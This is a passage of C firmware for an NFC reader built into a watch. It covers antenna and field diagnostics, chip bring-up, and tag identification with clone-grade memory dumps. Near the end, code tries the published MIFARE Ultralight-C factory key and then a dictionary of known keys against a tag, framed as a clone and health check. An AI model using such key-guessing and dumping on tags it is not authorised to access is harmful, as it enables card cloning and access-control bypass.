    if (fon != ERR_NONE) {
        ESP_LOGW(TAG, "  field-on handshake failed (fon=%d) — cannot measure; aborting", (int)fon);
        r->rfalFieldOff();
        ESP_LOGW(TAG, "==========================================================");
        return;
    }

    uint8_t a0 = 0, b0 = 0;
    r->st25r3916ReadRegister(ST25R3916_REG_ANT_TUNE_A, &a0);
    r->st25r3916ReadRegister(ST25R3916_REG_ANT_TUNE_B, &b0);
    uint8_t amp0 = 0, ph0 = 0;
    r->st25r3916MeasureAmplitude(&amp0);
    r->st25r3916MeasurePhase(&ph0);
    ESP_LOGW(TAG, "  baseline  : ANT_TUNE_A=0x%02X B=0x%02X -> amp=0x%02X phase=0x%02X", a0, b0, amp0, ph0);

    uint8_t amp_lo_a = 0xFF, amp_hi_a = 0x00;        /* amplitude span across the A sweep */
    ESP_LOGW(TAG, "  -- sweep ANT_TUNE_A (B held 0x%02X) --", b0);
    for (int v = 0; v <= 0xF0; v += 0x10) {
        r->st25r3916WriteRegister(ST25R3916_REG_ANT_TUNE_A, (uint8_t)v);
        vTaskDelay(pdMS_TO_TICKS(3));
        uint8_t amp = 0, ph = 0;
        r->st25r3916MeasureAmplitude(&amp);
        r->st25r3916MeasurePhase(&ph);
        if (amp < amp_lo_a) { amp_lo_a = amp; }
        if (amp > amp_hi_a) { amp_hi_a = amp; }
        ESP_LOGW(TAG, "    A=0x%02X -> amp=0x%02X phase=0x%02X", v, amp, ph);
    }
    r->st25r3916WriteRegister(ST25R3916_REG_ANT_TUNE_A, a0);

    uint8_t amp_lo_b = 0xFF, amp_hi_b = 0x00;        /* amplitude span across the B sweep */
    ESP_LOGW(TAG, "  -- sweep ANT_TUNE_B (A held 0x%02X) --", a0);
    for (int v = 0; v <= 0xF0; v += 0x10) {
        r->st25r3916WriteRegister(ST25R3916_REG_ANT_TUNE_B, (uint8_t)v);
        vTaskDelay(pdMS_TO_TICKS(3));
        uint8_t amp = 0, ph = 0;
        r->st25r3916MeasureAmplitude(&amp);
        r->st25r3916MeasurePhase(&ph);
        if (amp < amp_lo_b) { amp_lo_b = amp; }
        if (amp > amp_hi_b) { amp_hi_b = amp; }
        ESP_LOGW(TAG, "    B=0x%02X -> amp=0x%02X phase=0x%02X", v, amp, ph);
    }
    r->st25r3916WriteRegister(ST25R3916_REG_ANT_TUNE_B, b0);

    /* RFAL hill-climb from the current caps (NULL params = defaults, start = current ANT_TUNE). It
     * leaves the caps at its best find; we log that then restore the analog-config values below. */
    struct st25r3916AatTuneResult res;
    memset(&res, 0, sizeof res);
    ReturnCode te = r->st25r3916AatTune(NULL, &res);
    ESP_LOGW(TAG, "  AatTune   : err=%d -> aat_a=0x%02X aat_b=0x%02X pha=0x%02X amp=0x%02X measures=%u",
             (int)te, res.aat_a, res.aat_b, res.pha, res.amp, (unsigned)res.measureCnt);

    r->st25r3916WriteRegister(ST25R3916_REG_ANT_TUNE_A, a0);
    r->st25r3916WriteRegister(ST25R3916_REG_ANT_TUNE_B, b0);
    r->rfalFieldOff();

    int span_a = (int)amp_hi_a - (int)amp_lo_a;
    int span_b = (int)amp_hi_b - (int)amp_lo_b;
    ESP_LOGW(TAG, "  amp span  : A-sweep=%d  B-sweep=%d  (0..255 amplitude units)", span_a, span_b);
    ESP_LOGW(TAG, "  VERDICT   : span near 0 -> varactors do nothing here = AAT dead end (HW limit);");
    ESP_LOGW(TAG, "              large span -> varactors live; a tuned cap may lift weak-card coupling.");
    ESP_LOGW(TAG, "==========================================================");
}

/* 2-D AAT grid (bridge `test aat2`), with read-backs. The board is ST's AAT reference topology (LilyGo
 * schematic: tunable caps C99/C100/C101 on AAT_A/AAT_B), so the fixed parts alone are not expected to
 * resonate — yet the 1-D sweep above moves nothing. This settles whether the D/A outputs are really
 * driving: it re-asserts aat_en (the D/As only drive while en=1 and aat_en=1, §4.2.3), logs IO_CONF2 /
 * OP_CONTROL, walks a 5x5 A x B grid with 20 ms settle + register read-back, then holds each extreme for
 * 300 ms in case the bias network is slow. Amplitude in mVpp at RFI, phase in degrees (90 = resonance). */
static void hw_aat2_sweep(void)
{
    RfalRfST25R3916Class *r = s_reader;
    if (r == NULL || s_nfc == NULL) { return; }
    ESP_LOGW(TAG, "==== NFC AAT GRID (range diag) — keep cards away from the watch ====");

    s_nfc->rfalNfcaPollerInitialize();
    ReturnCode fon = r->rfalFieldOnAndStartGT();
    if (fon != ERR_NONE) {
        ESP_LOGW(TAG, "  field-on handshake failed (fon=%d) — aborting", (int)fon);
        r->rfalFieldOff();
        return;
    }
    r->st25r3916SetRegisterBits(ST25R3916_REG_IO_CONF2, ST25R3916_REG_IO_CONF2_aat_en);
    nfc_log_regs(r, "aat-grid");

    uint8_t a0 = 0, b0 = 0;
    r->st25r3916ReadRegister(ST25R3916_REG_ANT_TUNE_A, &a0);
    r->st25r3916ReadRegister(ST25R3916_REG_ANT_TUNE_B, &b0);

    static const uint8_t pts[] = { 0x00, 0x40, 0x80, 0xC0, 0xFF };
    uint8_t amp_lo = 0xFF, amp_hi = 0, ph_lo = 0xFF, ph_hi = 0;
    bool readback_ok = true;
    for (size_t ia = 0; ia < sizeof pts; ia++) {
        char line[160];
        size_t lp = 0;
        for (size_t ib = 0; ib < sizeof pts; ib++) {
            r->st25r3916WriteRegister(ST25R3916_REG_ANT_TUNE_A, pts[ia]);
            r->st25r3916WriteRegister(ST25R3916_REG_ANT_TUNE_B, pts[ib]);
            vTaskDelay(pdMS_TO_TICKS(20));
            uint8_t ra = 0, rb = 0, amp = 0, ph = 0;
            r->st25r3916ReadRegister(ST25R3916_REG_ANT_TUNE_A, &ra);
            r->st25r3916ReadRegister(ST25R3916_REG_ANT_TUNE_B, &rb);
            if (ra != pts[ia] || rb != pts[ib]) { readback_ok = false; }
            r->st25r3916MeasureAmplitude(&amp);
            r->st25r3916MeasurePhase(&ph);
            if (amp < amp_lo) { amp_lo = amp; }
            if (amp > amp_hi) { amp_hi = amp; }
            if (ph < ph_lo) { ph_lo = ph; }
            if (ph > ph_hi) { ph_hi = ph; }
            lp += (size_t)snprintf(line + lp, sizeof line - lp, " B%02X:%02X/%02X", pts[ib], amp, ph);
        }
        ESP_LOGW(TAG, "  A=0x%02X (amp/phase):%s", pts[ia], line);
    }
    for (int e = 0; e < 2; e++) {
        uint8_t v = e ? 0xFF : 0x00;
        r->st25r3916WriteRegister(ST25R3916_REG_ANT_TUNE_A, v);
        r->st25r3916WriteRegister(ST25R3916_REG_ANT_TUNE_B, v);
        vTaskDelay(pdMS_TO_TICKS(300));
        uint8_t amp = 0, ph = 0;
        r->st25r3916MeasureAmplitude(&amp);
        r->st25r3916MeasurePhase(&ph);
        ESP_LOGW(TAG, "  hold A=B=0x%02X 300 ms: amp=0x%02X (%u mVpp) phase=0x%02X (%d deg)",
                 v, amp, nfc_amp_mvpp(amp), ph, nfc_phase_deg(ph));
    }
    r->st25r3916WriteRegister(ST25R3916_REG_ANT_TUNE_A, a0);
    r->st25r3916WriteRegister(ST25R3916_REG_ANT_TUNE_B, b0);
    nfc_log_regs(r, "aat-grid-end");
    r->rfalFieldOff();

    ESP_LOGW(TAG, "  grid: amp 0x%02X..0x%02X (%u..%u mVpp)  phase 0x%02X..0x%02X (%d..%d deg)  readback=%s",
             amp_lo, amp_hi, nfc_amp_mvpp(amp_lo), nfc_amp_mvpp(amp_hi), ph_lo, ph_hi,
             nfc_phase_deg(ph_hi), nfc_phase_deg(ph_lo), readback_ok ? "ok" : "MISMATCH");
    ESP_LOGW(TAG, "  (RFAL's AAT targets amp 196 / phase 128 = 90 deg; a live varactor moves both visibly)");
    ESP_LOGW(TAG, "==========================================================");
}

/* Regulator sweep (bridge `test nfcreg`): carrier on, compare auto (Adjust Regulators = VDD_TX - 250 mV,
 * §4.4.10) against manual rege 3.1..3.4 V (Table 92, 3.3 V mode), logging VDD_RF under load, i_lim (the
 * 350 mArms limiter) and the antenna amplitude/phase. Restores auto (or the active override) after. */
static void hw_reg_sweep(void)
{
    RfalRfST25R3916Class *r = s_reader;
    if (r == NULL || s_nfc == NULL) { return; }
    ESP_LOGW(TAG, "==== NFC REGULATOR SWEEP (range diag) — keep cards away from the watch ====");

    s_nfc->rfalNfcaPollerInitialize();
    ReturnCode fon = r->rfalFieldOnAndStartGT();
    if (fon != ERR_NONE) {
        ESP_LOGW(TAG, "  field-on handshake failed (fon=%d) — aborting", (int)fon);
        r->rfalFieldOff();
        return;
    }
    uint16_t vdd = r->st25r3916MeasureVoltage(ST25R3916_REG_REGULATOR_CONTROL_mpsv_vdd);
    ESP_LOGW(TAG, "  VDD (= VDD_TX) = %u mV", (unsigned)vdd);

    for (int step = 0; step < 5; step++) {
        uint8_t code = 0;
        if (step == 0) {
            uint16_t mv = 0;
            r->st25r3916AdjustRegulators(&mv);
        } else {
            code = (uint8_t)(0x0BU + (unsigned)step);   /* 0xC=3.1 V, 0xD=3.2, 0xE=3.3, 0xF=3.4 */
            r->st25r3916ChangeRegisterBits(ST25R3916_REG_REGULATOR_CONTROL,
                                           ST25R3916_REG_REGULATOR_CONTROL_reg_s | ST25R3916_REG_REGULATOR_CONTROL_rege_mask,
                                           (uint8_t)(ST25R3916_REG_REGULATOR_CONTROL_reg_s |
                                                     (code << ST25R3916_REG_REGULATOR_CONTROL_rege_shift)));
        }
        vTaskDelay(pdMS_TO_TICKS(10));
        uint16_t vrf = r->st25r3916MeasureVoltage(ST25R3916_REG_REGULATOR_CONTROL_mpsv_vdd_rf);
        uint16_t va  = r->st25r3916MeasureVoltage(ST25R3916_REG_REGULATOR_CONTROL_mpsv_vdd_a);
        uint8_t amp = 0, ph = 0, rr = 0;
        r->st25r3916MeasureAmplitude(&amp);
        r->st25r3916MeasurePhase(&ph);
        r->st25r3916ReadRegister(ST25R3916_REG_REGULATOR_RESULT, &rr);
        if (step == 0) {
            ESP_LOGW(TAG, "  auto       : VDD_RF=%u VDD_A=%u mV  amp=0x%02X (%u mVpp) phase=%d deg  i_lim=%d REGR=0x%02X",
                     vrf, va, amp, nfc_amp_mvpp(amp), nfc_phase_deg(ph),
                     (rr & ST25R3916_REG_REGULATOR_RESULT_i_lim) ? 1 : 0, rr);
        } else {
            ESP_LOGW(TAG, "  rege 0x%X %u.%u V: VDD_RF=%u VDD_A=%u mV  amp=0x%02X (%u mVpp) phase=%d deg  i_lim=%d",
                     code, (unsigned)(24U + code - 5U) / 10U, (unsigned)(24U + code - 5U) % 10U, vrf, va,
                     amp, nfc_amp_mvpp(amp), nfc_phase_deg(ph), (rr & ST25R3916_REG_REGULATOR_RESULT_i_lim) ? 1 : 0);
        }
    }
    nfc_tune_apply_chip(r);   /* back to auto, or to the active `test tune reg=` override */
    r->rfalFieldOff();
    ESP_LOGW(TAG, "==========================================================");
}

/* External-field meter (bridge `test fieldmeter`): how strong a READER's field is at the watch. With our
 * own transmitter OFF, the external field detector compares RFI1 against a threshold (§4.2.10); step the
 * collision-avoidance threshold (rfe: 25..800 mVpp, the finest scale) upward and report the highest level
 * that still trips efd_o. Deliberately NOT Measure Amplitude: that command switches our own TX on (§4.4.8)
 * and so can never see a reader. Card emulation senses a reader through the peer-detection threshold
 * (trg, stock 105 mV), so a reading under ~105 mV means emulation cannot even wake at that distance.
 * Releases the shared SPI lock between samples so SD/LoRa are not fenced for the whole run. */
static void hw_field_meter(uint16_t secs)
{
    RfalRfST25R3916Class *r = s_reader;
    if (r == NULL) { return; }
    static const uint8_t  codes[] = { 0x8, 0x9, 0xA, 0xB, 0x0, 0xC, 0x1, 0xD, 0x2, 0xE, 0x3, 0xF, 0x4, 0x5, 0x6, 0x7 };
    static const uint16_t mvs[]   = {  25,  33,  47,  64,  75,  90, 105, 125, 150, 175, 205, 250, 290, 400, 560, 800 };
    const int n = (int)(sizeof codes);

    r->rfalFieldOff();
    uint8_t op0 = 0, fta0 = 0, ftd0 = 0;
    r->st25r3916ReadRegister(ST25R3916_REG_OP_CONTROL, &op0);
    r->st25r3916ReadRegister(ST25R3916_REG_FIELD_THRESHOLD_ACTV, &fta0);
    r->st25r3916ReadRegister(ST25R3916_REG_FIELD_THRESHOLD_DEACTV, &ftd0);
    r->st25r3916WriteRegister(ST25R3916_REG_OP_CONTROL,
                              (uint8_t)(ST25R3916_REG_OP_CONTROL_en | ST25R3916_REG_OP_CONTROL_en_fd_manual_efd_ca));
    vTaskDelay(pdMS_TO_TICKS(5));
    ESP_LOGW(TAG, "==== NFC FIELD METER %us — bring the watch up to a reader; level = reader field at RFI1 ====",
             (unsigned)secs);

    int last = -2, maxlvl = -1;
    unsigned samples = 0, hits = 0;
    uint32_t t0 = xTaskGetTickCount(), lastlog = 0;
    while ((xTaskGetTickCount() - t0) < pdMS_TO_TICKS((uint32_t)secs * 1000U)) {
        int lvl = -1;
        for (int i = 0; i < n; i++) {
            r->st25r3916ChangeRegisterBits(ST25R3916_REG_FIELD_THRESHOLD_ACTV,
                                           ST25R3916_REG_FIELD_THRESHOLD_ACTV_rfe_mask, codes[i]);
            r->st25r3916ChangeRegisterBits(ST25R3916_REG_FIELD_THRESHOLD_DEACTV,
                                           ST25R3916_REG_FIELD_THRESHOLD_DEACTV_rfe_mask, codes[i]);
            vTaskDelay(pdMS_TO_TICKS(1));
            uint8_t aux = 0;
            r->st25r3916ReadRegister(ST25R3916_REG_AUX_DISPLAY, &aux);
            if (aux & ST25R3916_REG_AUX_DISPLAY_efd_o) { lvl = i; } else { break; }
        }
        samples++;
        if (lvl >= 0) { hits++; }
        if (lvl > maxlvl) { maxlvl = lvl; }
        uint32_t now = xTaskGetTickCount();
        if (lvl != last || (now - lastlog) >= pdMS_TO_TICKS(1000)) {
            if (lvl < 0) {
                ESP_LOGW(TAG, "  field: none (< 25 mVpp)");
            } else if (lvl == n - 1) {
                ESP_LOGW(TAG, "  field: >= 800 mVpp");
            } else {
                ESP_LOGW(TAG, "  field: %u..%u mVpp%s", mvs[lvl], mvs[lvl + 1],
                         (mvs[lvl] >= 105) ? "" : "  (below the 105 mV emulation wake threshold)");
            }
            last = lvl;
            lastlog = now;
        }
        nocsif_sdcard_unlock();
        vTaskDelay(pdMS_TO_TICKS(200));
        while (!nocsif_sdcard_lock(1000)) { /* the caller expects the lock held on return */ }
    }

    r->st25r3916WriteRegister(ST25R3916_REG_FIELD_THRESHOLD_ACTV, fta0);
    r->st25r3916WriteRegister(ST25R3916_REG_FIELD_THRESHOLD_DEACTV, ftd0);
    r->st25r3916WriteRegister(ST25R3916_REG_OP_CONTROL, op0);
    if (maxlvl < 0) {
        ESP_LOGW(TAG, "  max: none (< 25 mVpp) over %u samples", samples);
    } else {
        ESP_LOGW(TAG, "  max: >= %u mVpp; field seen in %u/%u samples", mvs[maxlvl], hits, samples);
    }
    ESP_LOGW(TAG, "==========================================================");
}

/* First-use bring-up: rail + SPI + RFAL init. Runs on the worker, under the SD lock. */
static void bring_up(void)
{
    esp_err_t perr = nocsif_power_nfc_rail(true);
    if (perr != ESP_OK) {
        ESP_LOGE(TAG, "NFC rail enable failed: %s", esp_err_to_name(perr));
        publish_status("err");
        publish_readout("NFC rail failed — PMU not ready.");
        return;
    }
    vTaskDelay(pdMS_TO_TICKS(25));   /* let DLDO1 + the ST25R3916 power-on settle before the first SPI read */

    if (!ensure_spi()) {
        publish_status("err");
        publish_readout("SPI bus init failed.");
        return;
    }

    if (s_reader == NULL) {
        s_reader = new RfalRfST25R3916Class(&s_spi, NFC_PIN_CS, NFC_PIN_IRQ, NFC_SPI_HZ);
        s_nfc    = new RfalNfcClass(s_reader);
        s_mf1    = new RfalMf1Class(s_reader);   /* T7: shares the same low-level reader */
    }

    /* The first IC_IDENTITY read right after the rail comes up is occasionally racy — the
     * ST25R3916 isn't fully settled (or a glitch on the shared SPI3 bus) — so rfalNfcInitialize
     * returns ERR_HW_MISMATCH (36) and the Read screen used to dead-end at "NFC error" until a
     * reboot. The chip is known-good (it reads tags), so re-attempt a few times with a short
     * settle (each rfalNfcInitialize re-issues SET_DEFAULT, so a retry is a clean restart). */
    ReturnCode err = ERR_NONE;
    for (int attempt = 0; attempt < 4; attempt++) {
        err = s_nfc->rfalNfcInitialize();
        if (err == ERR_NONE) {
            if (attempt > 0) ESP_LOGW(TAG, "rfalNfcInitialize OK on attempt %d", attempt + 1);
            break;
        }
        ESP_LOGW(TAG, "rfalNfcInitialize attempt %d failed: %d — retrying", attempt + 1, (int)err);
        vTaskDelay(pdMS_TO_TICKS(30));
    }
    if (err != ERR_NONE) {
        ESP_LOGE(TAG, "rfalNfcInitialize failed: %d (rail/SPI/IRQ/chip)", (int)err);
        publish_status("err");
        publish_readout("Init failed — check rail / SPI / IRQ.");
        /* Drop the RFAL objects so the next tap re-tries a clean bring-up. */
        delete s_mf1;    s_mf1 = NULL;
        delete s_nfc;    s_nfc = NULL;
        delete s_reader; s_reader = NULL;
        return;
    }
    s_brought_up = true;
    s_available  = true;
    ESP_LOGI(TAG, "rfalNfcInitialize OK — ST25R3916 up");

    /* Clone-grade dump buffer (PSRAM): T2T pages / NFC-V blocks land here for the hex view
     * and the later save/copy step. 4 KB covers MIFARE 4K / NTAG216 / typical NFC-V. */
    if (s_dump == NULL) {
        s_dump     = (uint8_t *)heap_caps_malloc(4096, MALLOC_CAP_SPIRAM);
        s_dump_cap = (s_dump != NULL) ? 4096 : 0;
    }

    publish_readout("Chip ready. Tap Read Tag to scan.");
}

/* ====================================================================================
 * M6-P2 — universal reader
 *
 * The read flow auto-detects any HF tag (NFC-A / -B / -F / -V / ST25TB) and gathers everything
 * it can: technology, chip model, memory geometry, identity bytes (clone-grade), and — for the
 * families wired so far (T2T, NFC-V, FeliCa / NFC-F and ST25TB / SRIx) — the full memory image into
 * s_dump. The ST25R3916 is 13.56 MHz HF only; 125 kHz LF tags cannot be read on this hardware.
 * NFC-B deep read is the remaining increment; ISO14443-B tags are identified here but not block-dumped.
 * ==================================================================================== */

#define NFC_SCAN_CYCLE_MS  350U   /* one auto-detect discovery cycle while WAITING */

/* Wall-clock bound for one activated transceive. ISO-DEP application-selects (SELECT PPSE, SELECT
 * AID) can answer well past a tag's normal turnaround — the card runs its application logic before
 * replying — so this is deliberately generous. A tight bound clips the in-flight response and the
 * card's late reply then surfaces as the *next* command's answer, desyncing the whole APDU pipeline
 * (the "PPSE seen on the next exchange" bug). A genuinely dead card is still bounded by this. */
#define NFC_XCHG_TIMEOUT_MS  1500U
/* If an exchange overruns NFC_XCHG_TIMEOUT_MS anyway, pump the worker up to this long to drain it to
 * a terminal (non-BUSY) state before returning, so RFAL is back at idle and the straggler reply can
 * never be mistaken for the next command's — the next rfalNfcDataExchangeStart begins clean. */
#define NFC_XCHG_DRAIN_MS     400U

/* Generic activated-device transceive (used for EMV/ISO-DEP APDUs, GET_VERSION, etc.). Pumps the
 * RFAL worker until the exchange finishes or NFC_XCHG_TIMEOUT_MS elapses; on an overrun it drains the
 * exchange so the pipeline stays in sync. Returns ERR_NONE + the byte count in rxOut, or ERR_TIMEOUT. */
static ReturnCode nfc_xchg(const uint8_t *tx, uint16_t txLen,
                           uint8_t *rx, uint16_t rxCap, uint16_t *rxOut, uint32_t fwt)
{
    uint8_t  *rxData = NULL;
    uint16_t *rxLen  = NULL;
    if (rxOut != NULL) { *rxOut = 0; }
    ReturnCode e = s_nfc->rfalNfcDataExchangeStart((uint8_t *)tx, txLen, &rxData, &rxLen, fwt);
    if (e != ERR_NONE) { return e; }
    uint32_t deadline = xTaskGetTickCount() + pdMS_TO_TICKS(NFC_XCHG_TIMEOUT_MS);
    do {
        s_nfc->rfalNfcWorker();
        e = s_nfc->rfalNfcDataExchangeGetStatus();
        if (e == ERR_BUSY) { vTaskDelay(pdMS_TO_TICKS(1)); }
    } while (e == ERR_BUSY && (int32_t)(xTaskGetTickCount() - deadline) < 0);
    if (e == ERR_BUSY) {
        /* Deadline hit mid-exchange. Drain the worker to a terminal state so the card's late reply
         * resolves HERE instead of colliding with the next Start, then report this one as timed out. */
        uint32_t drain = xTaskGetTickCount() + pdMS_TO_TICKS(NFC_XCHG_DRAIN_MS);
        do {
            s_nfc->rfalNfcWorker();
            e = s_nfc->rfalNfcDataExchangeGetStatus();
            if (e == ERR_BUSY) { vTaskDelay(pdMS_TO_TICKS(1)); }
        } while (e == ERR_BUSY && (int32_t)(xTaskGetTickCount() - drain) < 0);
        return ERR_TIMEOUT;
    }
    if (e != ERR_NONE) { return e; }
    uint16_t n = (rxLen != NULL) ? *rxLen : 0;
    if (n > rxCap) { n = rxCap; }
    if (rx != NULL && rxData != NULL && n > 0) { memcpy(rx, rxData, n); }
    if (rxOut != NULL) { *rxOut = n; }
    return ERR_NONE;
}

/* NFC-A GET_VERSION (0x60) → name NTAG / Ultralight-EV1 and their storage size. */
static void classify_t2t_version(const uint8_t *v, nocsif_nfc_info_t *in)
{
    uint8_t vendor = v[1], ptype = v[2], storage = v[6];
    if (vendor == 0x04 && ptype == 0x04) {          /* NXP NTAG */
        switch (storage) {
            case 0x0F: snprintf(in->model, sizeof in->model, "NTAG213"); in->mem_bytes = 144; in->block_count = 45;  break;
            case 0x11: snprintf(in->model, sizeof in->model, "NTAG215"); in->mem_bytes = 504; in->block_count = 135; break;
            case 0x13: snprintf(in->model, sizeof in->model, "NTAG216"); in->mem_bytes = 888; in->block_count = 231; break;
            default:   snprintf(in->model, sizeof in->model, "NTAG (storage 0x%02X)", storage);                      break;
        }
    } else if (vendor == 0x04 && ptype == 0x03) {   /* NXP MIFARE Ultralight EV1 */
        switch (storage) {
            case 0x0B: snprintf(in->model, sizeof in->model, "MIFARE Ultralight EV1 (MF0UL11)"); in->mem_bytes = 48;  in->block_count = 20; break;
            case 0x0E: snprintf(in->model, sizeof in->model, "MIFARE Ultralight EV1 (MF0UL21)"); in->mem_bytes = 128; in->block_count = 41; break;
            default:   snprintf(in->model, sizeof in->model, "MIFARE Ultralight EV1");                                                      break;
        }
    } else {
        snprintf(in->model, sizeof in->model, "Type 2 tag (vendor 0x%02X)", vendor);
    }
}

/* ====================================================================================
 * T6 — Ultralight-C 3DES AUTHENTICATE + NTAG read counter + READ_SIG originality signature.
 *
 * Three keyless / default-key follow-on probes for the Type-2 (NTAG / Ultralight) family, run only
 * after the universal read already has the mandatory pages so a failure can't cost the main dump:
 *   - Ultralight-C (MF0ICU2): the 2-key-3DES mutual AUTHENTICATE (0x1A) with the FACTORY DEFAULT
 *     key — it tells the operator whether a UL-C still carries its transport key (a health / clone
 *     indicator) without ever revealing or changing it. 3DES is composed from the self-contained
 *     single-DES in iclass_crypto.c (ESP-IDF's mbedTLS DES is compiled out).
 *   - NTAG21x NFC read counter (READ_CNT 0x39 02): a 3-byte monotonically-rising tap counter.
 *   - Originality signature (READ_SIG 0x3C 00): the 32-byte ECC signature NXP factory-programs.
 *     Surfaced as present / absent (a non-blank 32-byte reply), NOT an EC public-key chain verify.
 * ==================================================================================== */

/* 2-key 3DES EDE on one block, over the shared single-DES. key = K1(8) || K2(8); decrypt reverses. */
static void tdes2_block(int decrypt, const uint8_t key[16], const uint8_t in[8], uint8_t out[8])
{
    uint8_t a[8], b[8];
    if (!decrypt) { nocsif_des_ecb(0, key, in, a); nocsif_des_ecb(1, key + 8, a, b); nocsif_des_ecb(0, key, b, out); }
    else          { nocsif_des_ecb(1, key, in, a); nocsif_des_ecb(0, key + 8, a, b); nocsif_des_ecb(1, key, b, out); }
}

/* MIFARE Ultralight-C mutual authenticate with the factory default key. Standard 2K-3DES in CBC with
 * a continuous IV chain: the reader DECRYPTS what the card sends and ENCRYPTS what it replies (the
 * ISO/IEC-10116 convention the UL-C datasheet + reference stacks use). Returns 2 = default key
 * authenticated, 1 = UL-C present but the default key was rejected (custom key loaded), 0 = the tag
 * did not answer the 0x1A challenge (not an Ultralight-C).
 *
 * ON-HARDWARE BRING-UP: if a known factory-fresh UL-C reports "1 / custom key", flip
 * UL_C_SEND_ENCRYPTS to 0 — that selects the alternative DESFire-D40 "decrypt-to-send" CBC
 * convention. It is the one bit of this handshake that can't be settled without a tag in hand. */
#define UL_C_SEND_ENCRYPTS 1
/* The published UL-C factory transport key (the "BREAKMEIFYOUCAN!" Semnox byte order). */
static const uint8_t ULC_FACTORY_KEY[16] = { 0x49,0x45,0x4D,0x4B,0x41,0x45,0x52,0x42,
                                             0x21,0x4E,0x41,0x43,0x55,0x4F,0x59,0x46 };
static uint8_t ulc_auth_try(const uint8_t K[16])
{
    uint8_t tx[17], rx[32]; uint16_t rl = 0;

    tx[0] = 0x1A; tx[1] = 0x00;
    if (nfc_xchg(tx, 2, rx, sizeof rx, &rl, RFAL_FWT_NONE) != ERR_NONE || rl < 9 || rx[0] != 0xAFu) {
        return 0;                                        /* no 0x1A challenge -> not Ultralight-C */
    }
    uint8_t ekRndB[8]; memcpy(ekRndB, rx + 1, 8);

    uint8_t RndB[8];
    tdes2_block(UL_C_SEND_ENCRYPTS ? 1 : 0, K, ekRndB, RndB);   /* IV = 0 for the first block     */
    uint8_t RndBr[8]; for (int i = 0; i < 8; i++) { RndBr[i] = RndB[(i + 1) & 7]; }  /* rotate L 1 B */

    uint8_t RndA[8];
    for (int i = 0; i < 8; i++) { RndA[i] = (uint8_t)(esp_random() & 0xFFu); }

    uint8_t blk[8], ek1[8], ek2[8];
    for (int i = 0; i < 8; i++) { blk[i] = (uint8_t)(RndA[i]  ^ ekRndB[i]); }   /* CBC IV = ekRndB  */
    tdes2_block(UL_C_SEND_ENCRYPTS ? 0 : 1, K, blk, ek1);
    for (int i = 0; i < 8; i++) { blk[i] = (uint8_t)(RndBr[i] ^ ek1[i]); }
    tdes2_block(UL_C_SEND_ENCRYPTS ? 0 : 1, K, blk, ek2);

    tx[0] = 0xAF; memcpy(tx + 1, ek1, 8); memcpy(tx + 9, ek2, 8);
    if (nfc_xchg(tx, 17, rx, sizeof rx, &rl, RFAL_FWT_NONE) != ERR_NONE || rl < 9 || rx[0] != 0x00u) {
        return 1;                                        /* answered the challenge but rejected the key */
    }
    uint8_t RndAr[8];
    tdes2_block(UL_C_SEND_ENCRYPTS ? 1 : 0, K, rx + 1, RndAr);  /* decrypt ek(RndA')               */
    for (int i = 0; i < 8; i++) { RndAr[i] ^= ek2[i]; }         /* CBC IV = last sent block ek2     */
    uint8_t exp[8]; for (int i = 0; i < 8; i++) { exp[i] = RndA[(i + 1) & 7]; }
    return (memcmp(RndAr, exp, 8) == 0) ? 2 : 1;
}

/* UL-C 3DES AUTHENTICATE probe with the factory default key first, then the built-in UL-C dictionary
 * (KD_ULC — the published Momentum/Proxmark 16-byte 2K-3DES keys). Returns 0 (not UL-C / no 0x1A
 * challenge), 1 (UL-C present but no known key opened it), 2 (factory default authenticated) or 3 (a
 * DICTIONARY key authenticated — *key_idx gets its KD_ULC index). NEVER reveals or changes the key; a
 * health / clone indicator only. Bounded: the dictionary is ~50 keys and each attempt is two short
 * frames (no field cycle), so the whole probe is well under the read budget. The 0x1A handshake is
 * re-issued per key (the first phase is non-committal; only a wrong 0xAF reply is rejected), which the
 * UL-C spec allows; if a tag desyncs after a rejected key on hardware, re-select between tries. */
static uint8_t ulc_auth_probe(int16_t *key_idx)
{
    if (key_idx) { *key_idx = -1; }
    uint8_t r = ulc_auth_try(ULC_FACTORY_KEY);
    if (r != 1) { return r; }                 /* 0 = not UL-C, 2 = factory default opened it */

    int n = nocsif_keydict_ulc_count();       /* factory rejected -> walk the UL-C dictionary */
    for (int i = 0; i < n; i++) {
        uint8_t K[NOCSIF_KEYDICT_ULC_KEY_LEN];
        if (!nocsif_keydict_ulc_get(i, K)) { continue; }
        uint8_t ri = ulc_auth_try(K);
        if (ri == 0) { break; }               /* tag dropped off the bus — stop */
        if (ri == 2) { if (key_idx) { *key_idx = (int16_t)i; } return 3; }
    }
    return 1;                                  /* present, but no known key */
}

/* NTAG21x read counter (READ_CNT 0x39 02 -> 3 bytes LE) + READ_SIG (0x3C 00 -> 32-byte ECC
 * originality signature). No-ops on tags that don't support them (they just NAK / time out). */
static void ntag_counter_and_sig(nocsif_nfc_info_t *in)
{
    uint8_t tx[2], rx[48]; uint16_t rl = 0;

    tx[0] = 0x39; tx[1] = 0x02;
    if (nfc_xchg(tx, 2, rx, sizeof rx, &rl, RFAL_FWT_NONE) == ERR_NONE && rl >= 3) {
        in->ntag_counter         = (uint32_t)rx[0] | ((uint32_t)rx[1] << 8) | ((uint32_t)rx[2] << 16);
        in->ntag_counter_present = true;
    }
    tx[0] = 0x3C; tx[1] = 0x00;
    if (nfc_xchg(tx, 2, rx, sizeof rx, &rl, RFAL_FWT_NONE) == ERR_NONE && rl >= 32) {
        bool allz = true, allf = true;
        for (int i = 0; i < 32; i++) { if (rx[i] != 0x00u) { allz = false; } if (rx[i] != 0xFFu) { allf = false; } }
        in->sig_state = (allz || allf) ? 1 : 2;          /* 1 = blank / absent, 2 = signature present */
    }
    ESP_LOGW(TAG, "NTAG: counter=%s%06lX sig=%s",
             in->ntag_counter_present ? "" : "(n/a) ", (unsigned long)in->ntag_counter,
             in->sig_state == 2 ? "present" : in->sig_state == 1 ? "blank" : "n/a");
}

/* Name a MIFARE Classic variant and its geometry from the SAK (SEL_RES). */
static void classify_classic_sak(uint8_t sak, nocsif_nfc_info_t *in)
{
    in->block_size = 16;
    switch (sak) {
        case 0x08: case 0x01: case 0x28: snprintf(in->model, sizeof in->model, "MIFARE Classic 1K");  in->mem_bytes = 1024; in->block_count = 64;  break;
        case 0x09:                       snprintf(in->model, sizeof in->model, "MIFARE Classic Mini"); in->mem_bytes = 320;  in->block_count = 20;  break;
        case 0x18: case 0x38:            snprintf(in->model, sizeof in->model, "MIFARE Classic 4K");   in->mem_bytes = 4096; in->block_count = 256; break;
